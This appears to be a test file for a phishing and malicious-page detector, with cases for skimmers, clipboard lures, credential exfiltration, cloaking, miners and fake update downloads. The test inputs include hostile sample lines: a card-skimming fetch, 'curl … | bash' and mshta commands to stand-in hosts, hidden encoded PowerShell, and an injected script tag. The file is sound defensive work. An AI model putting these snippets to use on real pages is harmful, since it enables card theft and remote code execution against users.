/* This Source Code Form is subject to the terms of the Mozilla Public
 * License, v. 2.0. If a copy of the MPL was not distributed with this
 * file, You can obtain one at http://mozilla.org/MPL/2.0/. */

import assert from "node:assert/strict";
import { test } from "node:test";
import * as S from "../src/signals.mjs";
import { cardField, cap, ctx, emptyHooks, passwordField } from "./helpers.mjs";

const phishHost = { host: "nbe-secure-login.example", finalHost: "nbe-secure-login.example", pageDomain: "nbe-secure-login.example" };
const script = (text, over = {}) => ({ src: "", host: "www.site.test", inline: true, dynamic: false, thirdParty: false, bytes: text.length, text, ...over });
const words = n => Array.from({ length: n }, (_, i) => `word${i}`).join(" ");

test("an ordinary page raises no signal at all", () => {
  const c = cap();
  const x = ctx();
  for (const fn of S.ALL_SIGNALS) {
    assert.equal(fn(c, x), null, fn.name);
  }
});

test("a look-alike address is a medium signal, never decisive", () => {
  const s = S.lookalikeDomain(cap({ host: "paypa1.com", finalHost: "paypa1.com", pageDomain: "paypa1.com" }), ctx());
  assert.equal(s.id, "lookalike-domain");
  assert.equal(s.strength, "medium");
  assert.ok(s.score <= 55 && s.score >= 30);
  assert.equal(s.blocking, true);
});

test("a login form under a brand's name on another site is impersonation", () => {
  const c = cap({ ...phishHost, title: "National Bank of Egypt - Login", inputs: [passwordField] });
  const s = S.brandImpersonation(c, ctx());
  assert.equal(s.id, "brand-impersonation");
  assert.equal(s.strength, "strong");
  assert.match(s.evidence[0], /National Bank of Egypt/);
  // The brand's own site, no password field, or a payment name in the page lead: nothing.
  assert.equal(S.brandImpersonation({ ...c, host: "login.nbe.com.eg", finalHost: "login.nbe.com.eg", pageDomain: "nbe.com.eg" }, ctx()), null);
  assert.equal(S.brandImpersonation({ ...c, inputs: [] }, ctx()), null);
  const shop = cap({ title: "Checkout", text: "Pay with Visa or Mastercard. Total 120 EGP.", inputs: [cardField] });
  assert.equal(S.brandImpersonation(shop, ctx()), null);
});

test("credentials sent to a message service or another site are exfiltration", () => {
  const base = cap({ inputs: [passwordField] });
  const bot = S.credentialExfiltration({ ...base, forms: [{ resolved: "https://api.telegram.org/bot1:2/sendMessage" }] }, ctx());
  assert.equal(bot.strength, "strong");
  assert.equal(bot.score, 45);
  const other = S.credentialExfiltration({ ...base, forms: [{ resolved: "https://collector.other.test/x" }] }, ctx());
  assert.equal(other.strength, "medium");
  assert.equal(other.score, 25);
  assert.equal(S.credentialExfiltration({ ...base, forms: [{ resolved: "https://www.site.test/account" }] }, ctx()), null);
  assert.equal(S.credentialExfiltration({ ...base, forms: [{ resolved: "https://www.google.com/x" }] }, ctx()), null);
  assert.equal(S.credentialExfiltration(cap({ forms: [{ resolved: "https://api.telegram.org/bot1:2/sendMessage" }] }), ctx()), null);
  const inScript = S.credentialExfiltration({ ...base, scripts: [script("fetch('https://discord.com/api/webhooks/1/x',{method:'POST'})")] }, ctx());
  assert.equal(inScript.strength, "strong");
});

test("typed text that leaves for an unknown site is decisive; a tracker or the same site is not", () => {
  const hit = host => cap({ probe: { done: true, kind: "card", needles: ["4111"], hits: [{ host, method: "POST", where: "body", url: `https://${host}/c` }] } });
  const s = S.inputLeak(hit("collector.other.test"), ctx());
  assert.equal(s.strength, "decisive");
  assert.match(s.evidence[0], /test card number/);
  assert.equal(S.inputLeak(hit("a.metrics.test"), ctx()), null);
  assert.equal(S.inputLeak(hit("api.site.test"), ctx()), null);
});

test("a drawn browser window with a foreign address and a password field is browser-in-browser", () => {
  const bitb = [{ text: "https://accounts.google.com/signin", hasPassword: true, hasField: true, hasIframe: false }];
  const s = S.browserInBrowser(cap({ bitb }), ctx());
  assert.equal(s.strength, "strong");
  assert.equal(S.browserInBrowser(cap({ bitb: [{ ...bitb[0], text: "https://www.site.test/signin" }] }), ctx()), null);
  assert.equal(S.browserInBrowser(cap({ bitb: [{ ...bitb[0], hasPassword: false, hasField: false }] }), ctx()), null);
});

test("hidden code is weak or medium and capped; plain code is nothing", () => {
  const hidden = `${Array.from({ length: 30 }, (_, i) => `var _0x${(0x2000 + i).toString(16)}=${i};`).join("")}eval(atob("YWxlcnQoMSk="));`;
  const s = S.obfuscatedScript(cap({ scripts: [script(hidden)] }));
  assert.equal(s.id, "obfuscated-script");
  assert.equal(s.strength, "medium");
  assert.ok(s.score <= 35);
  assert.equal(S.obfuscatedScript(cap({ scripts: [script("var a=1;function f(){return a}")] })), null);
});

test("scripts added at run time from odd hosts are injected scripts", () => {
  const hooks = { ...emptyHooks(), dynamicScripts: [{ src: "http://203.0.113.5/x.js", dynamic: true }] };
  const s = S.injectedScript(cap({ hooks }), ctx());
  assert.equal(s.strength, "medium");
  assert.match(s.evidence[0], /IP address/);
  const own = { ...emptyHooks(), dynamicScripts: [{ src: "https://cdn.site.test/a.js", dynamic: true }] };
  assert.equal(S.injectedScript(cap({ hooks: own }), ctx()), null);
  const known = { ...emptyHooks(), dynamicScripts: [{ src: "https://www.google.com/a.js", dynamic: true }] };
  assert.equal(S.injectedScript(cap({ hooks: known }), ctx()), null);
  const written = { ...emptyHooks(), writes: [{ text: '<script src="//evil.other.test/a.js"></script>' }] };
  assert.equal(S.injectedScript(cap({ hooks: written }), ctx()).strength, "weak");
});

test("a third-party script that reads the card field and sends it is a skimmer", () => {
  const text = "var n=document.querySelector('[name=cardnumber]').value;fetch('https://x.other.test/c',{method:'POST',body:n});";
  const third = (over = {}) => script(text, { src: "https://cdn.other.test/s.js", host: "cdn.other.test", inline: false, thirdParty: true, ...over });
  const s = S.skimmer(cap({ inputs: [cardField], scripts: [third()] }), ctx());
  assert.equal(s.strength, "strong");
  assert.equal(s.score, 55);
  assert.equal(S.skimmer(cap({ inputs: [cardField], scripts: [third({ host: "www.google.com" })] }), ctx()), null);
  assert.equal(S.skimmer(cap({ inputs: [cardField], scripts: [third({ text: "var n=1;" })] }), ctx()), null);
  assert.equal(S.skimmer(cap({ inputs: [cardField], scripts: [script(text)] }), ctx()), null);
  assert.equal(S.skimmer(cap({ scripts: [third()] }), ctx()), null);
});

test("a chain through unfamiliar domains is weak or medium, a short link is not counted", () => {
  const chain = urls => urls.map((url, i) => ({ kind: "http", url, at: i }));
  const three = S.redirects(cap({ chain: chain(["https://a.one.test/", "https://b.two.test/", "https://c.three.test/"]) }), ctx());
  assert.equal(three.strength, "medium");
  const two = S.redirects(cap({ chain: chain(["https://a.one.test/", "https://b.two.test/"]) }), ctx());
  assert.equal(two.strength, "weak");
  const short = S.redirects(cap({ chain: chain(["https://bit.ly/x", "https://a.one.test/"]) }), ctx());
  assert.equal(short, null);
  const tds = S.redirects(cap({ chain: chain(["https://a.one.test/click.php?subid=1", "https://b.two.test/"]) }), ctx());
  assert.ok(tds.evidence.some(e => /traffic distribution/.test(e)));
  assert.equal(S.redirects(cap({ metaRefresh: "0;url=https://x.other.test/" }), ctx()).strength, "weak");
});

test("a page that differs for a crawler is cloaking", () => {
  const text = words(120);
  const same = { finalHost: "www.site.test", pageDomain: "site.test", hasPassword: false, downloads: 0, textLength: text.length, text, status: 200 };
  const c = cap({ text, inputs: [passwordField], botView: { ...same, hasPassword: true } });
  assert.equal(S.cloaking(c, ctx()), null);
  const diff = S.cloaking({ ...c, botView: { ...same, textLength: 40, text: "Welcome" } }, ctx());
  assert.equal(diff.strength, "medium");
  assert.equal(diff.evidence.length, 2);
  const moved = S.cloaking({ ...c, botView: { ...same, hasPassword: true, pageDomain: "other.test" } }, ctx());
  assert.match(moved.evidence[0], /sent to other.test/);
  assert.equal(S.cloaking({ ...c, finalHost: "www.google.com", botView: { ...same, textLength: 40, text: "Welcome" } }, ctx()), null);
  assert.equal(S.cloaking(cap({ text }), ctx()), null);
});

test("a copied command plus a paste lure is decisive; either alone is not", () => {
  const lure = "To continue press Win + R, then Ctrl+V and Enter. Verify you are human.";
  const hooks = text => ({ ...emptyHooks(), clipboard: [{ text }] });
  const win = hooks("powershell -w hidden -enc AAAA");
  const decisive = S.clipboardLure(cap({ text: lure, hooks: win }));
  assert.equal(decisive.strength, "decisive");
  assert.equal(decisive.score, 90);
  assert.equal(S.clipboardLure(cap({ hooks: win })).strength, "strong");
  assert.equal(S.clipboardLure(cap({ text: lure, hooks: hooks("ABC123") })).strength, "medium");
  assert.equal(S.clipboardLure(cap({ hooks: hooks("ABC123") })), null);
  assert.equal(S.clipboardLure(cap({ text: lure })), null);
  assert.equal(S.clipboardLure(cap({ text: lure, hooks: hooks("curl -s https://x.other.test/a | bash") })).strength, "decisive");
  const decoded = { ...emptyHooks(), decoded: ["mshta https://x.other.test/a"] };
  assert.equal(S.clipboardLure(cap({ text: lure, hooks: decoded })).strength, "decisive");
  const viaScript = S.clipboardLure(cap({ scripts: [script("navigator.clipboard.writeText('powershell -enc AAAA')")] }));
  assert.equal(viaScript.strength, "strong");
});

test("a program that downloads by itself, dressed as an update, is strong", () => {
  const dl = (over = {}) => ({ url: "https://dl.other.test/get", filename: "ChromeSetup.exe", magic: "4d5a9000", sha256: "ab".repeat(32), afterClick: false, ...over });
  const fake = cap({ text: "Your browser is out of date. Update your Chrome now.", downloads: [dl()] });
  const s = S.executableDownload(fake, ctx());
  assert.equal(s.strength, "strong");
  assert.equal(s.score, 75);
  assert.equal(S.executableDownload(cap({ downloads: [dl({ afterClick: true })] }), ctx()).score, 60);
  assert.equal(S.executableDownload(cap({ downloads: [dl({ filename: "invoice.pdf.exe" })] }), ctx()).score, 80);
  assert.equal(S.executableDownload(cap({ downloads: [dl({ filename: "files.zip", magic: "504b0304" })] }), ctx()).score, 35);
  assert.equal(S.executableDownload(cap({ downloads: [dl({ filename: "paper.pdf", magic: "25504446" })] }), ctx()), null);
  assert.equal(S.executableDownload(cap({ downloads: [dl({ url: "https://www.site.test/" })], url: "https://www.site.test/" }), ctx()), null);
});

test("miner names, pool hosts and wasm with workers are told apart", () => {
  const mined = script("var m = new CoinHive.Anonymous('key'); m.start();");
  const pool = cap({ scripts: [mined], requests: [{ host: "ws1.coinhive.com", thirdParty: true }] });
  const s = S.miner(pool, ctx());
  assert.equal(s.strength, "decisive");
  assert.ok(s.score >= 85);
  assert.equal(S.miner(cap({ scripts: [mined] }), ctx()).strength, "medium");
  const hooks = { ...emptyHooks(), wasm: [{ bytes: 4000 }], workers: [{ inline: true }, { inline: true }], hardwareReads: 4 };
  const wasm = S.miner(cap({ hooks }), ctx());
  assert.equal(wasm.score, 25);
  assert.equal(wasm.strength, "medium");
  assert.equal(S.miner(cap({ scripts: [script("var a=1")] }), ctx()), null);
  const login = S.miner(cap({ scripts: [script('ws.send(JSON.stringify({"method":"login","params":{"pass":"x","agent":"w"}}))')] }), ctx());
  assert.equal(login.score, 30);
});

test("tracker density and fingerprinting raise a privacy level, never a blocking signal", () => {
  const tracker = h => /^t\d+\.test$/.test(h);
  const requests = n => Array.from({ length: n }, (_, i) => ({ host: `t${i}.test`, thirdParty: true }));
  const heavy = S.privacySignal(cap({ requests: requests(30) }), ctx({ tracker }));
  assert.equal(heavy.blocking, false);
  assert.equal(heavy.strength, "medium");
  assert.ok(heavy.score <= 30);
  assert.equal(S.privacy(cap({ requests: requests(30) }), ctx({ tracker })).level, "heavy");
  assert.equal(S.privacy(cap({ requests: requests(15) }), ctx({ tracker })).level, "elevated");
  assert.equal(S.privacy(cap({ requests: requests(3) }), ctx({ tracker })).level, "normal");
  assert.equal(S.privacySignal(cap({ requests: requests(3) }), ctx({ tracker })), null);
  const hooks = { ...emptyHooks(), canvas: [{ w: 200, h: 50, colors: 3, chars: 20, saved: false, script: "https://t1.test/fp.js" }], rtc: 1 };
  const fp = S.privacy(cap({ hooks }), ctx());
  assert.equal(fp.fingerprinting.length, 2);
  assert.equal(fp.level, "elevated");
  const small = { ...emptyHooks(), canvas: [{ w: 8, h: 8, colors: 1, chars: 1, saved: false }] };
  assert.equal(S.fingerprinting(cap({ hooks: small })).length, 0);
});

test("a certificate issued in the last three days is a weak hint only", () => {
  const now = Date.parse("2026-12-11T12:00:00Z");
  const fresh = S.freshCertificate(cap({ meta: { certNotBefore: "2026-12-11T06:00:00Z" } }), now);
  assert.equal(fresh.strength, "weak");
  assert.equal(S.freshCertificate(cap({ meta: { certNotBefore: "2026-11-01T00:00:00Z" } }), now), null);
  assert.equal(S.freshCertificate(cap(), now), null);
});
